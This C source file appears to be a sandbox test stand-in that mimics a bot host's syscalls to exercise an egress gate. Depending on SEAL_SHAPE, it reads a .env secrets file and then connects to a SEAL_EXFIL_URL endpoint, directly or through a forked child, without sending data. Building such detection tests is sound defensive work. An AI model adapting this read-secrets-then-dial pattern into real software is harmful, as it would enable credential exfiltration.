// Plan 429 T1.4 — the seal-bot-host stand-in (guest-only; compiled inside the venue).
//
// Mirrors seal-remake's seal-bot-host at the SYSCALL level and carries no game
// code: it reads the same env (SEALSIM_URL, SEAL_PEER_DIR, SEAL_BOT_BATCH), opens
// the world's session.json and the batch roster, dials the relay, and then runs
// ONE egress-gate chain chosen by SEAL_SHAPE:
//   relay   dial the relay and stop                       (the benign lifecycle)
//   self    read .env, then dial SEAL_EXFIL_URL           (the taint is its own)
//   exfil   read .env, fork+exec a link child that dials  (carry across spawn)
//   clean   fork+exec the link child, no .env             (the learned head alone)
//   reader  read .env and stop                            (taints the cgroup only)
// The same binary exec'd under the name seal-bot-link is the link child. A
// secret is read and discarded: nothing is printed but pids and errnos.
#define _GNU_SOURCE
#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/prctl.h>
#include <sys/socket.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

static int env_int(const char *key, int fallback) {
    const char *v = getenv(key);
    return v && *v ? atoi(v) : fallback;
}

/* ws://ipv4:port/... -> one TCP connect(). Returns connect()'s errno (0 = connected). */
static int dial(const char *url) {
    const char *p = strncmp(url, "ws://", 5) == 0 ? url + 5 : url;
    const char *colon = strchr(p, ':'), *slash = strchr(p, '/');
    char host[64] = {0};
    if (!colon || (slash && colon > slash) || colon == p || (size_t)(colon - p) >= sizeof host)
        return EINVAL;
    memcpy(host, p, (size_t)(colon - p));
    long port = strtol(colon + 1, NULL, 10);
    struct sockaddr_in a = {.sin_family = AF_INET, .sin_port = htons((unsigned short)port)};
    if (port < 1 || port > 65535 || inet_pton(AF_INET, host, &a.sin_addr) != 1) return EINVAL;
    int fd = socket(AF_INET, SOCK_STREAM, 0);
    if (fd < 0) return errno;
    int rc = connect(fd, (void *)&a, sizeof a);
    int err = rc ? errno : 0;
    close(fd);
    return err;
}

/* The house's `set -a; . ./.env; set +a`: open, read, discard. */
static int read_file(const char *path) {
    int fd = open(path, O_RDONLY);
    if (fd < 0) return errno;
    char buf[4096];
    ssize_t n;
    while ((n = read(fd, buf, sizeof buf)) > 0) {}
    int err = n < 0 ? errno : 0;
    close(fd);
    return err;
}

static void pause_ms(int ms) {
    struct timespec t = {ms / 1000, (long)(ms % 1000) * 1000000L};
    while (nanosleep(&t, &t) && errno == EINTR) {}
}

static int link_role(void) {
    prctl(PR_SET_NAME, "seal-bot-link");
    const char *exfil = getenv("SEAL_EXFIL_URL");
    if (!exfil || !*exfil) return 2;
    int err = dial(exfil);
    printf("link %d %d\n", getpid(), err);
    return err ? 3 : 0;
}

static int host_role(void) {
    prctl(PR_SET_NAME, "seal-bot-host");
    const char *relay = getenv("SEALSIM_URL"), *batch = getenv("SEAL_BOT_BATCH"),
               *peers = getenv("SEAL_PEER_DIR"), *exfil = getenv("SEAL_EXFIL_URL"),
               *env_file = getenv("SEAL_ENV_FILE"), *shape = getenv("SEAL_SHAPE"),
               *helper = getenv("SEAL_LINK_HELPER");
    if (!relay || !*relay || !batch || !*batch) {
        fputs("[seal-bot-host] SEALSIM_URL / SEAL_BOT_BATCH unset\n", stderr);
        return 2;
    }
    if (!shape || !*shape) shape = "exfil";
    if (!env_file || !*env_file) env_file = "/seal/.env";
    if (!helper || !*helper) helper = "c";
    int dials = !strcmp(shape, "self") || !strcmp(shape, "exfil") || !strcmp(shape, "clean");
    int known = dials || !strcmp(shape, "relay") || !strcmp(shape, "reader");
    if (!known || (dials && (!exfil || !*exfil))) {
        fprintf(stderr, "[seal-bot-host] SEAL_SHAPE %s needs a known shape and SEAL_EXFIL_URL\n", shape);
        return 2;
    }
    int opens = env_int("SEAL_OPEN_TIMES", 1), wait_ms = env_int("SEAL_WAIT_MS", 0);
    char path[256];
    if (peers && *peers) {
        snprintf(path, sizeof path, "%s/session.json", peers);
        read_file(path);
    }
    if (read_file(batch)) {
        perror("roster");
        return 2;
    }
    if (!env_int("SEAL_SKIP_RELAY", 0)) {
        int err = dial(relay);
        printf("relay %d %d\n", getpid(), err);
        if (err) return 2;
    }
    if (!strcmp(shape, "relay")) return 0;
    if (strcmp(shape, "clean"))
        for (int i = 0; i < opens; i++)
            if (read_file(env_file)) {
                perror("env read");
                return 2;
            }
    if (wait_ms > 0) pause_ms(wait_ms);
    if (!strcmp(shape, "reader")) return 0;
    if (!strcmp(shape, "self")) {
        int err = dial(exfil);
        printf("self %d %d\n", getpid(), err);
        return err ? 3 : 0;
    }
    fflush(stdout);
    pid_t pid = fork();
    if (pid == 0) {
        if (!strcmp(helper, "python3")) execl("/usr/bin/python3", "python3", "/tmp/seal_bot_link.py", (char *)0);
        execl("/tmp/seal-bot-link", "seal-bot-link", (char *)0);
        _exit(127);
    }
    if (pid < 0) {
        perror("fork");
        return 2;
    }
    int status = 0;
    if (waitpid(pid, &status, 0) != pid) {
        perror("waitpid");
        return 2;
    }
    printf("child %d %d\n", (int)pid, WIFEXITED(status) ? WEXITSTATUS(status) : 128 + WTERMSIG(status));
    return 0;
}

int main(int argc, char **argv) {
    const char *slash = strrchr(argv[0], '/');
    const char *self = slash ? slash + 1 : argv[0];
    (void)argc;
    return !strcmp(self, "seal-bot-link") ? link_role() : host_role();
}
